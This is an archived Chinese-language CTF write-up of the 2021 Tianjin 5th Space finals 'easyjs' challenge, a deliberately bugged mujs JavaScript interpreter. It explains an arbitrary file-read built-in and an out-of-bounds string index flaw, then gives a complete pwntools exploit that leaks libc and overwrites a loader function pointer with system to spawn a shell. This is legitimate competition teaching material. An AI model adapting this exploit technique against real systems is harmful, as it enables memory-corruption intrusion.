---
title: 2021 天津第五空间线下赛 easyjs Writeup
author: xf1les@Xp0int
blog_name: Unaligned Stack Frame
blog_url: https://blog.xf1les.net/
source_url: https://blog.xf1les.net/2021/10/12/2021-5thspace-finals-easyjs
published_at: '2021-10-12'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Chs-Only
- Javascript
- OOB
- Writeup
summary: 2021 年天津第五空间大赛线下赛 easyjs Writeup
license: 版权归原作者所有
content_hash: sha256:4e7465af27900b03fff10f58b77203bbaac5e9a5d68e5c082c1f68c757d99474
---

> **原文标题**：2021 天津第五空间线下赛 easyjs Writeup
> **作者 / 博客**：xf1les@Xp0int（[Unaligned Stack Frame](https://blog.xf1les.net/)）
> **原文链接**：<https://blog.xf1les.net/2021/10/12/2021-5thspace-finals-easyjs>
> **发布日期**：2021-10-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

October 12, 2021

2021 年天津第五空间大赛线下赛 easyjs Writeup

## 1. 题目

[附件下载](/assets/files/2021/10/12/2021-5thspace-finals-easyjs/easyjs.zip)

LIBC 环境：`Ubuntu GLIBC 2.23-0ubuntu11.3`

从靶机上下载得到一个`mujs`程序。`checksec` 发现没有开启`PIE`和`Full RELRO`。

```
root@05a4d8780eeb:/pwn# checksec mujs
[*] '/pwn/mujs'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

运行`mujs`可以发现这是一个 Javascript 解释器。

用 IDA 打开发现程序没有 strip，完整保留着所有的函数名称和一些常量名。

![](./images/01.webp)

## 2. BUG 1（非预期？）

```
read("/flag")
```

事实上 mujs 有一个内置函数`read`可以读取任意文件。可能是出题人粗心，出题的时候没有把这个函数 nop 掉。

patch 方法很简单，直接把`jsB_read`函数中的`s[n] = 0`改成`s[0] = 0`就行了。

## 3. BUG 2

当意识到这是 JS 题目时，最先想到的是 OOB 漏洞。尝试了几轮，最后发现 字符串变量+大数值下标 时程序发生 crash。

```
a = '';
a[0x1000000]; // crash！
```

沿着 backtrace 找到`jsR_hasproperty`函数，发现访问字符串变量时：

1. 当下标为`0x1337`和`0x7331`时，可以泄露`__libc_start_main`和堆缓冲区地址（方式是将地址写入到储存字符串的缓冲区`u.number`中）；
2. 没有检查下标是否越界。

![](./images/02.webp)

类似地，`jsR_setproperty`函数（负责处理`a[X] = Y`或`a.X = Y`语句）也发现了出题人留下的漏洞。

![](./images/03.webp)

上图是处理字符串的这部分代码，被改成 将数据写到以缓冲区`u.number`前 8 字节为基址的任意偏移上了。

结合上述两个漏洞，我们能够实现**泄露 libc 与堆地址和任意地址写**。

## 4. EXP

说一下写 EXP 遇到的坑。

我一开始使用的是空字符串`a = ''`。然后发现触发漏洞之后，无论做什么`malloc()`都会报错。

![](./images/04.webp)

开 gdb 检查一下报错信息提到的堆地址。发现 mujs 越过缓冲区，直接把泄露的地址写到堆块头部上了。

![](./images/05.webp)

使用长度大于 8 的字符串就没问题 。估计 mujs 给空字符串分配了长度为 0 的缓冲区，导致触发漏洞的同时破坏了缓冲区相邻的堆块。

另外，由于受到今年 TCTF Final QuickJS 题的影响，以为 mujs 只能一次写 4 个字节数据（实际上可以直接写 8 字节的）。所以浪费了点时间将 EXP 中所有 8 字节 payload 拆成两个 4 字节。

![](./images/06.webp)

不过写 8 字节功能有 BUG。如图可能是浮点数转换精度有问题，把`/bin/sh`写成`0bin/sh`了。

---

首先使用`a[0x1337]`触发漏洞，然后访问`a[0]`~`a[6]`泄露 libc 地址。

```
p.sendlineafter('>', "a='aaaaaaaa'")
p.sendlineafter('>', "a[0x7331]")

addr = 0

for i in range(6):
    p.sendlineafter('>', "a[%d]" % i)
    p.recvline()
    n = int(p.recvline())
    if n < 0:
        n += 0x100
    addr += n << (i * 8)

libcbase = addr - 0x20750
```

然后通过`a`进行 libc 任意偏移写。这里我通过覆盖`dl.so`上的`_dl_rtld_lock_recursive`指针来 get shell。

```
system      = libcbase + 0x453a0
# _rtld_global+2312
rtld_global = libcbase + 0xb3f948
# _rtld_global->_dl_rtld_lock_recursive
rtld_lock_func_ptr = libcbase + 0xb3ff48

p.sendlineafter('>', "a[%d] = %d" % (rtld_lock_func_ptr-addr, system))
p.sendlineafter('>', "a[%d] = %d" % (rtld_global-addr,   0x6e69622f))
p.sendlineafter('>', "a[%d] = %d" % (rtld_global-addr+4, 0x68732f))

p.sendline("quit()") # call exit()
```

效果如下：

![](./images/07.webp)

当然也可以直接写 GOT 表，因为程序没有开启`PIE`和`Full RELRO`。

---

完整 EXP：

```
#!/usr/bin/env python3
from pwn import *
import warnings
warnings.filterwarnings("ignore", category=BytesWarning)

context(arch="amd64")
context(log_level="debug")

p = process("./mujs")

p.sendlineafter('>', "a='aaaaaaaa'")
p.sendlineafter('>', "a[0x7331]")

addr = 0

for i in range(6):
    p.sendlineafter('>', "a[%d]" % i)
    p.recvline()
    n = int(p.recvline())
    if n < 0:
        n += 0x100
    addr += n << (i * 8)

libcbase = addr - 0x20750
info("libc_main: 0x%lx", addr)
info("libcbase: 0x%lx", libcbase)

system      = libcbase + 0x453a0
# _rtld_global+2312
rtld_global = libcbase + 0xb3f948
# _rtld_global->_dl_rtld_lock_recursive
rtld_lock_func_ptr = libcbase + 0xb3ff48

p.sendlineafter('>', "a[%d] = %d" % (rtld_lock_func_ptr-addr, system))
p.sendlineafter('>', "a[%d] = %d" % (rtld_global-addr,   0x6e69622f))
p.sendlineafter('>', "a[%d] = %d" % (rtld_global-addr+4, 0x68732f))

p.sendline("quit()") # call exit()

p.interactive()
```

**Tags:**

[Chs-Only](/tags/chs-only),
[Javascript](/tags/javascript),
[OOB](/tags/oob),
[Writeup](/tags/writeup)

**Categories:**

[Writeup](/categories/writeup)

**Updated:** October 12, 2021

[Previous](/2021/10/11/welcome-to-jekyll/ "Welcome to Jekyll!
")
[Next](/2021/10/15/introduction-to-windows-x64-pwn-part-one/ "初试 Windows x64 Pwn（Part I）
")

#### Comments
